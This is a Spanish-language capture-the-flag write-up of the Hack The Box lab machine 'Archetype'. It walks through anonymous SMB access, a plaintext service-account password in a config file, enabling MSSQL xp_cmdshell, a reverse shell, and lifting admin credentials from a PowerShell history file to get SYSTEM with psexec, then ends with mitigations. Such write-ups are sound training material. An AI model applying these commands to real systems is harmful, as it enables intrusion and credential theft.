# Archetype — Hack The Box (Starting Point)

- **Categoría:** Starting Point (Tier 2 / Very Easy)
- **Sistema Operativo:** Windows
- **Vectores:** Enumeración SMB → Credenciales en archivo `.dtsConfig` → MSSQL `xp_cmdshell` → Escalada vía historial de PowerShell y `psexec.py`
- **Herramientas:** `nmap`, `smbclient`, `impacket-mssqlclient`, `impacket-psexec`, `nc`

---

## 1. Reconocimiento y Enumeración

Escaneo inicial de puertos TCP abiertos y detección de servicios:

```bash
nmap -p- --open -sS --min-rate 5000 -n -Pn 10.129.x.x -oN nmap_all.txt
nmap -sCV -p 135,139,445,1433 10.129.x.x -oN nmap_services.txt
```

Puertos relevantes detectados:
- `135/tcp` — Microsoft Windows RPC
- `139, 445/tcp` — SMB (`Microsoft-DS`)
- `1433/tcp` — Microsoft SQL Server (`MSSQL`)

---

## 2. Acceso Inicial (SMB → MSSQL `xp_cmdshell`)

Al listar los recursos compartidos SMB con sesión nula se identifica acceso de lectura sobre el recurso `backups`:

```bash
smbclient -N -L //10.129.x.x
smbclient -N //10.129.x.x/backups
```

Dentro de `backups` aparece el archivo de configuración SSIS `prod.dtsConfig` con credenciales en texto plano para la cuenta de servicio `ARCHETYPE\sql_svc`:

```xml
<ConfiguredValue>
  Data Source=.;Password=M3g4c0rp123;User ID=ARCHETYPE\sql_svc;Initial Catalog=Catalog;Provider=SQLNCLI10.1;
</ConfiguredValue>
```

Con esas credenciales nos autenticamos contra el servicio MSSQL en el puerto `1433` utilizando `impacket-mssqlclient` (con autenticación Windows):

```bash
python3 impacket/examples/mssqlclient.py ARCHETYPE/sql_svc:M3g4c0rp123@10.129.x.x -windows-auth
```

Una vez dentro de la consola SQL, habilitamos `xp_cmdshell` para ejecutar comandos del sistema operativo:

```sql
SELECT is_srvrolemember('sysadmin');
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

A partir de aquí descargamos `nc64.exe` mediante un servidor HTTP temporal en Python y obtenemos una reverse shell interactiva como `archetype\sql_svc`.

---

## 3. Escalada de Privilegios

Revisando el entorno del usuario y los privilegios locales (`whoami /priv`, `SeImpersonatePrivilege`) así como el historial de PowerShell en:

```powershell
type C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

Se localizan credenciales administrativas empleadas en tareas de mantenimiento previas (`net.exe use \Archetype\backups /user:administrator ...`). Usando `impacket-psexec` con dichas credenciales obtenemos consola con máximos privilegios (`NT AUTHORITY\SYSTEM`):

```bash
python3 impacket/examples/psexec.py administrator@10.129.x.x
```

---

## 4. Mitigación y Lecciones Aprendidas

1. **Eliminar acceso anónimo en SMB:** Restringir permisos de lectura en recursos compartidos internos como `backups`.
2. **No almacenar secretos en plano:** Evitar contraseñas sin cifrar en archivos `.dtsConfig` y limpiar historiales sensibles de `PSReadLine`.
3. **Hardening de MSSQL:** Mantener `xp_cmdshell` deshabilitado y aplicar el principio de mínimo privilegio sobre cuentas de servicio (`sql_svc`).
